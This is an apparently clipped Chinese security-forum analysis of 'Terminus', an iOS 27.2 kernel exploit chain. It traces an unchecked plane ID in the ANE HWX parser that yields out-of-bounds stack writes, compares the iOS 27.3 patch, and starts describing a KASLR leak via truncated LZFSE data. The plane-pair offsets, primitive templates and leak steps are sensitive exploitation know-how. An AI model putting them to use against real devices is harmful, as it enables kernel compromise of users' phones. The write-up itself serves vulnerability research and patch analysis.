---
title: 【看雪】Terminus 漏洞分析：iOS 27.2 (24B119) ANE HWX PlanarMap 越界写与内核读写利用
source: https://bbs.kanxue.com/thread-294081.htm
source_host: bbs.kanxue.com
clip_date: 2026-12-29T20:36:32+08:00
trace_id: 759e748a-78fb-4c61-8f1b-d951ae972fef
content_hash: 940b15e987e98ae8270c06e6fa39733776793ff91d2e11791d8aee357b8c72f6
status: synced
tags:
  - 看雪
series: null
feed_source: 看雪·二进制漏洞
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44575244-d011-812c-9aed-faae707fc85f
ioc:
  cves: []
  cwes: []
  hashes:
    - 0d0d25995622cbda5f92fe0ca6e430d70a70aefe4a0c919210044d6839111c42
    - 61919aab01dd5c3fa9e49fb1c244ba743637b25ea74cd37899f4922e0096541a
    - 769c71d4df1efa7e3b565f8116a14ec3e1b9ebedac659509b0db83276d7225b6
    - 8a112a1fd0823578766e5367139d5c363a4d8782a672f1c7407b4a8e4a52d5b5
    - 992ae39f2819472084a7070db8b8d081927238a1202c225a0afd9e9f8496e059
    - dbe619777d01f4878db55accaf296205a9e36e77d89a39d554240e1486d3125e
    - e59c3674e4450fcb02dc3eccde7b83a3
  domains: []
  tools: []
  techniques: []
---

> 目标设备：iPhone 11 Pro Max (`iPhone12,5`)，iOS 27.2 (`24B119`)  
> 分析样本： `iPhone12,3,iPhone12,5_27.2_24B119_Restore.ipsw`  
> 分析工具： `ipsw` 、IDA Pro 9.5、Xcode 27.2（iOS 27.2 SDK）、 `devicectl`  
> 验证方式：在已连接真机上构建并运行 Terminus Demo 的 `--krw-self-test` ，覆盖冷启动与缓存命中两次运行

* * *

## 1\. 结论摘要

Terminus 在 iOS 27.0–27.2.1 上利用两条支撑链建立沙箱应用可用的内核读写：

1.  **KASLR slide 恢复**：向 `com.apple.decmpfs` 注入截断的 LZFSE `bvxn` 流，让压缩文件读取返回未初始化的 VM free-list 页；通过内核栈 groom 泄漏包含返回地址的 16 KiB 页，再用精确 kernelcache 中的 `BL/BLR` 返回地址候选做投票，得到 slide。
2.  **ANE HWX 解析器越界写**： `com.apple.driver.AppleH11ANEInterface` （10.102.4）在反序列化 HWX `PlanarMap` 的属性 `0x581` 时，将攻击者可控的 plane ID 直接写入描述符 `+0x84` 。后续 `populateBindIO` 在绑定类型 4/5 路径中，把这个值乘以 4，作为两个仅有 4 个 `uint32_t` 项的栈上数组下标，且没有任何 `<= 3` 边界检查，造成 32 位越界写/加。成对的相邻 plane ID 可覆盖栈帧内相邻的两个 32 位字，形成 64 位写入，把解析器状态重定向到内核 scratch 中的伪造结构，最终转化为任意内核 zero/max/exact 写，并通过 `host_statistics64` 缓存重定向获得内核读。

本次本地 IPSW 与真机验证的关键数据：

| 项目  | 结果  |
| --- | --- |
| 系统版本 | iOS 27.2 (`24B119`)， `RELEASE_ARM64_T8030` |
| 内核版本 | `Darwin Kernel Version 27.2.0 ... root:xnu-13432.42.3~28` |
| `com.apple.kernel` UUID | `080AA3DC-3398-33F9-BAAB-F900BF0D4D6C` |
| 设备 ANE subtype | `3` （H12 系列） |
| 恢复的 KASLR slide | `0x37bb8000` |
| 运行时 `com.apple.kernel` 基址 | `0xfffffff03ebc4000` |

### 1.1 总体利用流程图

```
The "iframe" tag is not supported by your browser.
```

* * *

## 2\. 样本提取与取证环境

### 2.1 从 IPSW 提取文件

IPSW 只解压本次分析需要的组件：

```bash
unzip "iPhone12,3,iPhone12,5_27.2_24B119_Restore.ipsw" \
  BuildManifest.plist \
  kernelcache.release.iphone12 \
  Firmware/ane/h12_ane_fw_metis.im4p
```

原始 kernelcache 是 IMG4 容器，内部为 LZFSE(`bvx2`) 压缩；ANE 固件是 IM4P 容器。使用 `ipsw` 解包/解压：

```bash
ipsw kernel dec kernelcache.release.iphone12 -o kernelcache.macho
ipsw img4 im4p extract Firmware/ane/h12_ane_fw_metis.im4p \
  -o h12_ane_fw_metis.payload
ipsw kernel extract kernelcache.macho/kernelcache.release.iphone12.decompressed \
  com.apple.driver.AppleH11ANEInterface -o kexts
ipsw kernel extract kernelcache.macho/kernelcache.release.iphone12.decompressed \
  com.apple.AppleFSCompression.AppleFSCompressionTypeZlib -o kexts
```

文章用到的原始 KEXT 统一放在 `resources/` 目录（27.2 与 27.3 分目录保存）。

`BuildManifest.plist` 确认构建号为 `24B119` 、系统版本 `27.2` 。内核版本字符串：

```
Darwin Kernel Version 27.2.0: Tue Oct 13 21:42:30 PDT 2026;
root:xnu-13432.42.3~28/RELEASE_ARM64_T8030
```

解压后的 kernelcache 是 67,862,528 字节的 arm64e FILESET Mach-O，包含 256 条加载命令； `LC_FILESET_ENTRY` 中可见 `com.apple.kernel` 与 `com.apple.driver.AppleH11ANEInterface` 。

### 2.2 取证样本清单（SHA-256）

| 文件  | 大小/说明 | SHA-256 |
| --- | --- | --- |
| `kernelcache.release.iphone12` | 20.9 MiB，原始 IMG4/LZFSE | `769c71d4df1efa7e3b565f8116a14ec3e1b9ebedac659509b0db83276d7225b6` |
| `kernelcache.release.iphone12.decompressed` | 67,862,528 B，arm64e 内核文件集 | `8a112a1fd0823578766e5367139d5c363a4d8782a672f1c7407b4a8e4a52d5b5` |
| `com.apple.driver.AppleH11ANEInterface` | 1,926,264 B，ANE 宿主驱动 kext | `61919aab01dd5c3fa9e49fb1c244ba743637b25ea74cd37899f4922e0096541a` |
| `com.apple.AppleFSCompression.AppleFSCompressionTypeZlib` | 112 KiB，decmpfs 解压注册 kext | `dbe619777d01f4878db55accaf296205a9e36e77d89a39d554240e1486d3125e` |
| `h12_ane_fw_metis.payload` | 4.5 MiB，arm64 Mach-O preload，ANE 固件载荷 | `992ae39f2819472084a7070db8b8d081927238a1202c225a0afd9e9f8496e059` |
| `BuildManifest.plist` | 构建清单 | `0d0d25995622cbda5f92fe0ca6e430d70a70aefe4a0c919210044d6839111c42` |

IDA 加载信息：

-   内核文件集： `Apple XNU kernelcache for ARM64e-kpauth0` ，文件集 UUID `8CA0FDE9-4946-4F5B-D11A-9BC50B9C9CC5` ；
-   `com.apple.kernel` UUID： `080AA3DC-3398-33F9-BAAB-F900BF0D4D6C` ；
-   `AppleH11ANEInterface` ： `Mach-O file (KEXT_BUNDLE). ARM64e-kpauth0` ，UUID `1BA16C50-DADB-3D5F-93EA-5EEA7CDB2A5A` ，版本字符串 `10.102.4` ，静态地址 `0xfffffff007468c50` 。

> 说明：ANE 固件 `h12_ane_fw_metis.payload` 是运行在 ANE 侧的 arm64 Mach-O，不含宿主机侧 HWX 解析器；本次定位到的漏洞代码位于 `AppleH11ANEInterface` kext 中。IDA 对完整 kernelcache 只加载了主内核与部分段，KEXT 正文位于文件集未映射区域，因此需要单独提取 kext 后再加载分析。

### 2.3 模块来源、段地址与关键函数地址

#### 2.3.1 容器与模块入口

完整 kernelcache 在 IDA 中作为 `Apple XNU kernelcache for ARM64e-kpauth0` 加载，文件集头基址为 `0xfffffff007004000` ，大小 67,862,528 B，包含 256 条加载命令。 `LC_FILESET_ENTRY` 将逻辑模块映射到各自的文件偏移和加载地址，本次分析涉及：

| 模块  | 容器内来源 | 文件偏移 / 大小 | 加载地址 / 标识 | SHA-256 |
| --- | --- | --- | --- | --- |
| `com.apple.kernel` | 解压后 fileset 条目 #013 | `fileoff 0x8000` ，主内核 `image_size 0x3ff8000` | `0xfffffff00700c000` ，UUID `080AA3DC-3398-33F9-BAAB-F900BF0D4D6C` | 来自解压后 kernelcache `8a112a1f...a52d5b5` |
| `com.apple.AppleFSCompression.AppleFSCompressionTypeZlib` | fileset 条目 #074 | `fileoff 0x40c3d0` ，提取文件 112 KiB | `0xfffffff0074103d0` | `dbe61977...8d3125e` |
| `com.apple.driver.AppleH11ANEInterface` | fileset 条目 #082 | `fileoff 0x464c50` ，提取文件 `0x1d6478` B（1,926,264 B） | `0xfffffff007468c50` ，UUID `1BA16C50-DADB-3D5F-93EA-5EEA7CDB2A5A` ，版本 `10.102.4` | `61919aab...96541a` |
| `com.apple.kec.Compression` | fileset 条目 #180 | `fileoff 0x792da0` ，提取文件 64 KiB | `0xfffffff007796da0` | `a32e3dfc...badbef60` |
| `kernelcache.release.iphone12` （原始） | IPSW zip 根目录 | 20.9 MiB，IMG4 + LZFSE `bvx2` | 解压前容器 | `769c71d4...6d7225b6` |
| `h12_ane_fw_metis.im4p` / payload | IPSW `Firmware/ane/` | IM4P 载荷解出 `h12_ane_fw_metis.payload` 4.5 MiB，arm64 Mach-O preload | ANE 侧固件，不含宿主 HWX 解析器 | `992ae39f...8496e059` |
| `BuildManifest.plist` | IPSW zip 根目录 | 627 KiB | 确认 `27.2 / 24B119` | `0d0d2599...39111c42` |

主内核在解压后文件集中的关键段：

```
__TEXT         fileoff 0x0000000..0x0008000   vmaddr 0xfffffff007004000..0xfffffff00700c000
__PRELINK_TEXT fileoff 0x0008000..0x0bcc000   vmaddr 0xfffffff00700c000..0xfffffff007bd0000
__DATA_CONST   fileoff 0x0bcc000..0x110c000   vmaddr 0xfffffff007bd0000..0xfffffff008110000
__TEXT_EXEC    fileoff 0x1158000..0x3a54000   vmaddr 0xfffffff00815c000..0xfffffff00aa58000
__DATA         fileoff 0x3c84000..0x4000000   vmaddr 0xfffffff00ac88000..0xfffffff00b004000
__LINKEDIT     fileoff 0x4000000..0x40b8000   vmaddr 0xfffffff00b004000..0xfffffff00b0bc000
```

`AppleH11ANEInterface` 提取文件 `0x1d6478` 字节，在 IDA 中作为独立 `KEXT_BUNDLE` 加载，段布局如下：

| 段   | 文件偏移 | 大小  | 虚拟地址 | 权限  |
| --- | --- | --- | --- | --- |
| `__TEXT` | `0x000000` | `0x50000` | `0xfffffff007468c50` – `0xfffffff0074b8c50` | `r--` |
| `__TEXT_EXEC` | `0x050000` | `0x158000` | `0xfffffff008937e80` – `0xfffffff008a8fe80` | `r-x` |
| `__DATA` | `0x1a8000` | `0x8000` | `0xfffffff00ae0f468` – `0xfffffff00ae17468` | `rw-` |
| `__DATA_CONST` | `0x1b0000` | `0x24000` | `0xfffffff007ddfba8` – `0xfffffff007e03ba8` | `rw-` |
| `__LINKEDIT` | `0x1d4000` | `0x2478` | `0xfffffff00b050000` – `0xfffffff00b054000` | `r--` |

#### 2.3.2 关键函数与指令地址

`AppleH11ANEInterface` 中与本漏洞相关的静态地址（均为未加 slide 地址；IDA 文件偏移为上面 `__TEXT_EXEC` 的 `fileoff = 0x50000 + (VA - 0xfffffff008937e80)` ）：

| 符号/用途 | 虚拟地址 | kext 文件偏移 | 所属函数/说明 |
| --- | --- | --- | --- |
| `ZinRtDeserializeUtil::HandleOperationCommand` | `0xfffffff008a7b3f0` | `0x193570` | 反序列化命令流，属性表在此分发 |
| 属性 `0x581` 比较 | `0xfffffff008a7b7f0` | `0x193970` | `CMP W23, #0x581` |
| 属性 `0x581` 写入 `+0x84` | `0xfffffff008a7b944` | `0x193ac4` | `STR W22, [X26,#0x84]` ，无范围检查 |
| `traverseAllProcedureAndOperationGraphs` | `0xfffffff008964394` | `0x7c514` | 遍历 procedure/operation graph |
| `populateAllIOBinds` | `0xfffffff00897b550` | `0x936d0` | 准备栈上 0x80 B 结果对象 `SP+0x2A0+var_1D0` |
| `populateBindIO` 调用点 1 | `0xfffffff00897b890` | `0x93a10` | `BL sub_FFFFFFF00897C9D4` |
| `populateBindIO` 调用点 2 | `0xfffffff00897b980` | `0x93b00` | 第二条 `BL` 路径 |
| `populateBindIO` | `0xfffffff00897c9d4` | `0x94b54` | 绑定类型 4/5 的栈数组索引逻辑 |
| 读取 plane ID | `0xfffffff00897cb00` | `0x94c80` | `LDR W16, [X1,#0x84]` |
| 越界写 assignment | `0xfffffff00897cb1c` | `0x94c9c` | `STR W2, [X3]` ， `X3 = X13 + 4*plane` |
| 越界加 additive | `0xfffffff00897cb48` | `0x94cc8` | `STR W1, [X2]` ， `X2 = X12 + 4*plane` |
| 类型 5 读取 plane ID | `0xfffffff00897cc80` | `0x94e00` | `LDR W16, [X2,#0x84]` |
| 类型 5 越界写 | `0xfffffff00897cca4` | `0x94e24` | `STR W16, [X1]` |

其他辅助证据：

-   `AppleH11ANEInterface.__TEXT` 中的 `site.RtRuntimePlanarMapOperationDescriptionPrivate` 位于 `0xfffffff007478714` （kext 文件偏移 `0xfac4` ）；
-   `.hwx` 字符串位于 `0xfffffff00746c4e8` ，被函数 `0xfffffff008996b3c` （ `aneVnodeTrustVerification` 相关，负责 `.hwx` /`.bin` 路径校验）引用；
-   `plane count overrun` 位于 `0xfffffff0074b3e7f` 附近，被 `0xfffffff008a7659c` 、 `0xfffffff008a76698` 、 `0xfffffff008a76760` 等校验函数引用，说明解析器还有对 plane 数量的校验函数，但属性 `0x581` 的 plane ID 路径绕开了这类检查；
-   `com.apple.AppleFSCompression.AppleFSCompressionTypeZlib` 共 88 个函数，含 `decmpfs_vector` 、 `register_decmpfs_decompressor` 等字符串； `com.apple.kec.Compression` 中没有 `bvxn/LZFSE` 字符串，本次定位的漏洞主体仍是 `AppleH11ANEInterface` 。

### 2.4 IDA 分析过程

本次分析采用 idat/IDALib 无界面会话，流程如下：

1.  **打开完整 kernelcache 文件集**  
    用 `ipsw kernel dec` 解压 IMG4/LZFSE，得到 `kernelcache.release.iphone12.decompressed` ，再以 `Apple XNU kernelcache for ARM64e-kpauth0` 格式载入 IDA。数据库元数据：
    
    ```toml
    base_address = 0xfffffff007004000
    filesize     = 67,862,528
    md5          = e59c3674e4450fcb02dc3eccde7b83a3
    sha256       = 8a112a1fd0823578766e5367139d5c363a4d8782a672f1c7407b4a8e4a52d5b5
    ```
    
2.  **发现文件集内 KEXT 正文未被完整映射**  
    在完整 kernelcache 中搜索 `site.RtRuntimePlanarMapOperationDescriptionPrivate` 、`.hwx` 、 `HOST_VM_INFO64` 等字符串时， `find_bytes` 找不到匹配；读取对应地址反复得到 `0xff` 。这说明文件集条目的正文位于主内核映射之外，IDA 需要单独加载每个内嵌 KEXT。于是从 `LC_FILESET_ENTRY` 找到 `com.apple.driver.AppleH11ANEInterface` （ `fileoff 0x464c50` ）并用 `ipsw kernel extract` 单独导出。
    
3.  **加载目标 KEXT 并建立函数边界**  
    提取文件在 IDA 中显示为 `Mach-O file (KEXT_BUNDLE). ARM64e-kpauth0` ，基址 `0xfffffff007468c50` ，共 5,296 个函数；符号被剥离，函数名均为 `sub_*` 。因此采用“字符串 → 交叉引用 → 函数”的路径定位关键代码：
    
    -   搜索 `populateBindIO` 得到字符串 `0xfffffff007469fb9` ，其交叉引用落在 `0xfffffff00897afec` 、 `0xfffffff00897c9d4` 、 `0xfffffff0089550e0` ；
    -   搜索 `populateAllIOBinds` 得到 `0xfffffff00746b674` ，交叉引用落在 `0xfffffff00897b550` ；
    -   搜索 `traverseAllProcedureAndOperationGraphs` 得到 `0xfffffff00746af40` ，交叉引用落在 `0xfffffff008964394` ；
    -   搜索 `.hwx` 得到 `0xfffffff00746c4e8` ，交叉引用落在 `0xfffffff008996b3c` ；
    -   反向用 `db.xrefs.to_ea()` 检查调用关系，得到 `traverseAll... (0x...964394) → populateAllIOBinds (0x...97b550) → populateBindIO (0x...97c9d4)` 。
4.  **从属性 `0x581` 追到漏洞写入点**  
    对 `__TEXT_EXEC` 范围 `0xfffffff008937e80` – `0xfffffff008a8ba34` 做立即数搜索 `find_imm(..., 0x581)` ，唯一命中 `0xfffffff008a7b7f0` 。对所属函数 `0xfffffff008a7b3f0` 反编译，函数内日志字符串给出了完整符号 `ZinRtDeserializeUtil::HandleOperationCommand(...)` ；沿控制流确认 `0x581` 分支把 `W22` 写入 `[X26,#0x84]` 且无范围检查。
    
5.  **分析 `populateBindIO` 的栈数组与无界索引**  
    对 `0xfffffff00897c9d4` 反编译并核对汇编，确认函数参数 `a3` 是 `populateAllIOBinds` 栈上的 0x80 B 结果对象，类型 4 路径把 `a3+0x1C` 、 `a3+0x2C` 设为两张 4 项 `uint32_t` 数组基址， `node+0x84` 的 plane ID 乘以 4 后直接索引且没有 `<=3` 检查； `CMP X16, W16, SXTW` 只是符号扩展检查，不是范围检查。类型 5 路径在 `0xfffffff00897cc80` 起重复同样逻辑。
    
6.  **与 HWX 模板和 Terminus 运行时互证**  
    用 `sources/krw/hwx_layout.m` 相同的字段规则遍历 `resources/*.hwx` ，确认模板中真实存在 `plane=105/106` 、 `235/236` 、 `251/252` 等 PlanarMap，并对照 `sources/krw/krw_ane_read.m` 、 `krw_ane_write.m` 的 patch 逻辑：
    
    -   zero/read/max 模板通过修改 `PlanarMap + 0x9c` 的 assignment 字段携带目标地址/值；
    -   真机推得 `ANE subtype=3` 、read plane 235/236、write plane 91/92，对应 `zero_h12_template.hwx` 与 `read_h12_template.hwx` ；
    -   最后用真机运行日志与 `krw-slide-cache.plist` 验证静态布局、布局地址和原语可用性。

IDA 分析流程图：

```
The "iframe" tag is not supported by your browser.
```

* * *

## 3\. 漏洞根因：IDA 反汇编取证

以下地址均为未加 slide 的静态地址（运行时加 slide `0x37bb8000` ）。

### 3.1 HWX 模板与 PlanarMap

Terminus 的 `resources/*_template.hwx` 是 64 KiB/80 KiB 的 HWX 容器，文件头为 `0xbeefface` ，内部包含 Mach-O 风格的 runtime section、符号表和重定位表。 `sources/krw/hwx_layout.m` 通过扫描 runtime section 识别 `PlanarMap` 记录：

-   `+0x04` ： `sizeWords` ；
-   `+0x24` ：opcode，必须为 `4` ；
-   `+0x34` ：mapType，family 为 `6/7/8` ；
-   `+0x58` ：prefix symbol（带重定位）；
-   `+0x64` ： **plane ID**；
-   `+0x9c` ：assignment 字段；
-   `+0xb8` ：additive 字段；
-   `+0xd8` ：group symbol（带重定位）。

本地模板中可直接观察到超出正常范围 `0..3` 的 plane ID，例如：

| 模板  | 文件偏移 | mapType | plane | 说明  |
| --- | --- | --- | --- | --- |
| `zero_template.hwx` | `0x5608` | `0x80002` | `105` | 低 32 位赋值槽 |
| `zero_template.hwx` | `0x573c` | `0x80001` | `106` | 高 32 位赋值槽 |
| `zero_h12_template.hwx` | `0x45f0` | `0x80002` | `105` | 真机 H12 使用的 zero 模板 |
| `zero_h12_template.hwx` | `0x4724` | `0x80001` | `106` | 真机 H12 使用的 zero 模板 |
| `read_h12_template.hwx` | `0x52bc` | `0x80001` | `235` | read sink low（saved x27） |
| `read_h12_template.hwx` | `0x54dc` | `0x80002` | `236` | read sink high |
| `read_h12_template.hwx` | `0x53cc` | `0x80001` | `251` | common 组低地址 |
| `read_h12_template.hwx` | `0x55ec` | `0x80001` | `252` | common 组高地址 |
| `read_h13_template.hwx` | `0x52bc/0x54dc` | `0x80001/0x80002` | `237/238` | redirect 几何的 read sink |
| `zero_h18_template.hwx` | `0x40d0/0x4204` | `0x70002/0x60001` | `104/103` | redirect 辅助 pair |

### 3.2 属性 0x581 写入 +0x84

在 `AppleH11ANEInterface` 中，函数 `0xfffffff008a7b3f0` 内嵌的日志字符串包含完整函数签名：

```
ZinComputeProgramStatus ZinRtDeserializeUtil::HandleOperationCommand(
    const ZinComputeProgramRT *const, RtProcedureGraphNode *,
    RtOperationDescription *, ZinRtDeserializeUtil::ZinRtCommandIterator &)
```

反序列化迭代器 `sub_FFFFFFF008A78C8C` 每次取出一个 `(command, value)` 对，低 32 位作为命令 ID（ `W23` ），高 32 位作为值（ `W22` ）。关键指令序列如下：

```
; 0xfffffff008a7b7f0: 属性 0x581 分支
CMP     W23, #0x581
B.EQ    loc_FFFFFFF008A7B940
CMP     W23, #0x582
B.NE    def_FFFFFFF008A7B6A8

; 0xfffffff008a7b940: 属性 0x581 处理
CBZ     W19, loc_FFFFFFF008A7C088
STR     W22, [X26,#0x84]     ; plane ID 写入描述符对象 +0x84
B       def_FFFFFFF008A7B6A8
```

相邻属性 `0x580` 的处理在 `0xfffffff008a7b858` 将值写入 `[X26,#0x80]` 。从 `0x581` 的处理可以看到：

-   代码只检查了 `W19` （对象/运行模式标志）， **没有对 `W22` 做 `0..3` 的范围检查**；
-   该值被原样保存到描述符对象 `X26 + 0x84` ，后续绑定解析阶段会直接读取该字段作为数组下标。

### 3.3 populateBindIO 的无界数组索引

调用链（从日志字符串和交叉引用确认）：

```
traverseAllProcedureAndOperationGraphs  0xfffffff008964394
        └── populateAllIOBinds           0xfffffff00897b550
                └── populateBindIO       0xfffffff00897c9d4   (本路径)
```

`populateBindIO` （ `0xfffffff00897c9d4` ）内部包含字符串引用 `"populateBindIO"` ；它由 `populateAllIOBinds` 在 `0xfffffff00897b890` 、 `0xfffffff00897b980` 两处调用，传入的 `a3` 是 `populateAllIOBinds` 栈上的 0x80 字节结果对象（ `SP + 0x2A0 + var_1D0` ）。

在绑定类型 4/5 的路径中，代码初始化两个 4 项 `uint32_t` 数组：

-   第一张表基址： `X12 = X20 + 0x1C` （索引范围 `+0x1C..+0x2B` ）；
-   第二张表基址： `X13 = X20 + 0x2C` （索引范围 `+0x2C..+0x3B` ）。

随后遍历绑定节点，读取节点 `+0x84` 的 plane ID 并直接索引：

```dockerfile
; 0xfffffff00897caf4 .. 0xfffffff00897cb48
LDR     X1,  [X0,X17,LSL#3]       ; node
LDR     X16, [X1,#0x98]           ; 描述符数据指针
LDR     X2,  [X16,#0x28]          ; 32 位 assignment 值
LDR     W16, [X1,#0x84]           ; plane ID（来自属性 0x581）
LSL     X16, X16, #2
CMP     X16, W16,SXTW             ; 只检查 32->64 符号扩展，不检查 <=3
ADD     X3,  X13, W16,SXTW
...
STR     W2,  [X3]                 ; *(X20+0x2C+4*plane) = assignment

LDR     W16, [X1,#0x84]
LSL     X16, X16, #2
ADD     X2,  X12, W16,SXTW
...
LDR     W16, [X1,#0x90]           ; additive
LDR     W1,  [X2]
ADD     W1,  W1, W16
STR     W1,  [X2]                 ; *(X20+0x1C+4*plane) += additive
```

类型 5 路径（ `0xfffffff00897cc80..0xfffffff00897ccf0` ）重复同样模式，只是两张表基址交换。

**核心问题**：正常的 `0..3` plane 只会落在两张 4 项数组内；而属性 `0x581` 写入的 `+0x84` 值不受限制， `plane * 4` 会直接越过两张表，覆盖 `populateAllIOBinds` 栈帧内的相邻局部变量。编译器生成的 `CMP X16, W16, SXTW` 只是 32 位索引转 64 位时的符号扩展检查，不是上界检查。

其中 `+0x1C` 表用于 `+= additive` ， `+0x2C` 表用于 `= assignment` 。按代码计算越界偏移（相对 `populateBindIO` 输出对象 `X20` ）：

| plane | 数组 A (`+0x1C + 4*plane` ，additive) | 数组 B (`+0x2C + 4*plane` ，assignment) | 典型用途 |
| --- | --- | --- | --- |
| 91 / 92 | `+0x188` / `+0x18C` | `+0x198` / `+0x19C` | legacy write pair |
| 93 / 94 | `+0x190` / `+0x194` | `+0x1A0` / `+0x1A4` | redirect write pair |
| 103 / 104 | `+0x1B8` / `+0x1BC` | `+0x1C8` / `+0x1CC` | H18 redirect pair |
| 105 / 106 | `+0x1C0` / `+0x1C4` | `+0x1D0` / `+0x1D4` | zero pair |
| 235 / 236 | `+0x3C8` / `+0x3CC` | `+0x3D8` / `+0x3DC` | H12 read sink pair |
| 237 / 238 | `+0x3D0` / `+0x3D4` | `+0x3E0` / `+0x3E4` | H13/redirect read sink pair |
| 251 / 252 | `+0x408` / `+0x40C` | `+0x418` / `+0x41C` | common group pair |

两个相邻 plane 会分别写入同一目标位置的相邻 32 位字，因此可以把模板中可 patch 的 `assignment` 字段低/高 32 位拼成一个 64 位值写入解析器栈帧，完成对解析器后续行为的劫持。

### 3.4 iOS 27.3 (24C69) 修复 diff

从新下载的 `iPhone12,3,iPhone12,5_27.3_24C69_Restore.ipsw` 中提取 `BuildManifest.plist` 、 `kernelcache.release.iphone12` 和 `Firmware/ane/h12_ane_fw_metis_release.im4p` ，用 `ipsw kernel dec` 解压并提取 `com.apple.driver.AppleH11ANEInterface` 后做二进制与 IDA 对比。27.3 内核版本为：

```
Darwin Kernel Version 27.3.0: Sat Nov 14 17:55:06 PST 2026;
root:xnu-13432.62.1~10/RELEASE_ARM64_T8030
```

#### 3.4.1 样本与模块差异

| 项目  | 27.2 (`24B119`) | 27.3 (`24C69`) |
| --- | --- | --- |
| 原始 kernelcache SHA-256 | `769c71d4...6d7225b6` | `b4329de8...37865a01` |
| 解压 kernelcache 大小 / SHA-256 | 67,862,528 B / `8a112a1f...a52d5b5` | 68,124,672 B / `98766de9...f250802` |
| `AppleH11ANEInterface` 提取大小 | 1,926,264 B (`0x1d6478`) | 2,057,744 B (`0x1f6610`) |
| kext 版本 / UUID | `10.102.4` / `1BA16C50-DADB-3D5F-93EA-5EEA7CDB2A5A` | `10.205.3` / `E30E40BA-6792-3C12-87E7-6926B4AC7A3A` |
| kext SHA-256 | `61919aab...96541a` | `46c6c291...ecae329` |
| kext fileset 条目 | `fileoff 0x464c50` ，基址 `0xfffffff007468c50` | `fileoff 0x465520` ，基址 `0xfffffff007469520` |
| `__TEXT_EXEC` 文件偏移 / 虚拟基址 | `0x50000` / `0xfffffff008937e80` | `0x58000` / `0xfffffff008947bc0` |
| `HandleOperationCommand` | `0xfffffff008a7b3f0` | `0xfffffff008a6f460` |
| `populateBindIO` | `0xfffffff00897c9d4` | `0xfffffff00898e26c` |

27.3 的 `__TEXT` 从 `0x50000` 扩大到 `0x58000` ，整个 kext 增大 131,480 字节； `__TEXT_EXEC` 相应后移 `0x8000` ，函数地址整体偏移，但函数形态保持对应。

#### 3.4.2 修复点：属性 0x581 反序列化处增加 plane ID 上界检查

27.2 中 `CMP W23, #0x581` 直接跳到 `0xfffffff008a7b940` ，随后 `STR W22, [X26,#0x84]` 无校验保存。27.3 中同一个属性分支（ `0xfffffff008a6f860` ）的跳转目标变为 `loc_FFFFFFF008A6F9B0` ：

```
; 27.3: 0xfffffff008a6f860
CMP     W23, #0x581
B.EQ    loc_FFFFFFF008A6F9B0

; loc_FFFFFFF008A6F9B0（27.3 新增校验）
LSR     X8, X23, #0x22          ; v33 >> 34 = 高 32 位值 >> 2，即 plane_value / 4
CBNZ    X8, loc_FFFFFFF008A7076C ; 非 0 表示 plane_value >= 4，进入报错路径
CBZ     W19, loc_FFFFFFF008A70384
STR     W22, [X26,#0x84]        ; 只有 0..3 才能写入描述符 +0x84
```

IDA 对 `HandleOperationCommand` 的伪代码更直观地显示了同一判断：

```c
if ((_DWORD)v33 != 1409) { ... }          // 1409 == 0x581
if (v33 >> 34 != 0) {                      // 高 32 位 value >> 2 != 0 → value >= 4
    sub_FFFFFFF008AB48FC(&_mh_kext_bundle_header, off_FFFFFFF007E11480,
                         16, "%s: plane id %u out of range",
                         "ZinComputeProgramStatus ZinRtDeserializeUtil::"
                         "HandleOperationCommand(...)", HIDWORD(v33));
    return 2;
}
```

错误路径 `0xfffffff008a7076c` 加载错误字符串 `"%s: plane id %u out of range"` （27.3 kext 文件偏移 `0x4a26c` ），调用日志函数 `sub_FFFFFFF008AB48FC` 后返回状态 `2` 。

对应的静态地址对照：

| 27.2 地址 | 27.3 地址 | 27.3 kext 文件偏移 | 作用  |
| --- | --- | --- | --- |
| `0xfffffff008a7b7f0` | `0xfffffff008a6f860` | `0x17fca0` | `CMP W23, #0x581` |
| `0xfffffff008a7b940` | `0xfffffff008a6f9b0` | `0x17fdf0` | 属性分支目标，27.3 增加 `LSR X8,X23,#0x22` |
| —   | `0xfffffff008a6f9b4` | `0x17fdf4` | `CBNZ X8, out-of-range` |
| `0xfffffff008a7b944` | `0xfffffff008a6f9bc` | `0x17fdfc` | `STR W22, [X26,#0x84]` （仅在 0..3 时到达） |
| —   | `0xfffffff008a7076c` | `0x180bac` | `"plane id %u out of range"` 报错并返回 2 |

#### 3.4.3 populateBindIO 本身没有增加边界检查

对比 27.2 与 27.3 的 `populateBindIO` 反编译结果，两版的数组索引逻辑逐行一致，仍然没有在 `node+0x84` 的 plane ID 使用前检查 `<=3` ：

```c
// 27.3 populateBindIO 0xfffffff00898e26c（与 27.2 0xfffffff00897c9d4 等价）
v24 = 4LL * *(unsigned int *)(v23 + 132);       // plane ID * 4
v26 = (_DWORD *)(v15 + (int)v24);               // a3 + 0x2C + plane*4
*v26 = *(_QWORD *)(*(_QWORD *)(v23 + 152) + 40LL);
v28 = 4LL * *(unsigned int *)(v23 + 132);
v29 = (_DWORD *)(v14 + (int)v28);               // a3 + 0x1C + plane*4
*v29 += *(_DWORD *)(v23 + 144);
```

27.3 对应指令地址：

```
; 0xfffffff00898e398 (27.2: 0xfffffff00897cb00)
LDR     W16, [X1,#0x84]        ; 仍直接读取 node+0x84 的 plane ID
LSL     X16, X16, #2
...
STR     W2,  [X3]               ; 0xfffffff00898e3b4 (27.2: 0xfffffff00897cb1c)
```

也就是说， **27.3 的修复是在反序列化入口 `HandleOperationCommand` 拒绝大于 3 的 plane ID，并不在 `populateBindIO` 的消费端添加检查**；一旦有其他路径绕过属性反序列化把非法 plane ID 写入 `+0x84` ， `populateBindIO` 的无界索引仍然存在。27.3 对应函数地址与指令见本节对照表，原始修复版 kext 保存在 `resources/27.3_24C69/com.apple.driver.AppleH11ANEInterface` 。

* * *

## 4\. KASLR 恢复、精确 kernelcache 布局与实测数据

要建立内核读写原语，还需要两项前提：恢复 KASLR slide，以及从精确 kernelcache 推导出后续 ANE 原语所需的内核地址与布局。下面的原语阶段直接使用这里得到的 slide、静态布局和设备几何。

`sources/kaslr/leak.c` 构造 `com.apple.decmpfs` xattr：

-   magic `0x636d7066` ，type 11（内联 LZFSE）， `uncompressed_size = 65536` ；
-   用 LZFSE 压缩 698 字节已知明文，得到单个 `bvxn` 块，再截掉末尾 22 字节，实际流长 42 字节；
-   设置 `UF_COMPRESSED` ， `mmap` 共享映射并 `msync(MS_INVALIDATE)` ；
-   随后 `pread(2)` 触发解压，解码器报告完整 65536 字节，但只有开头部分被初始化，剩余页面是 VM free list 中的旧内核页。

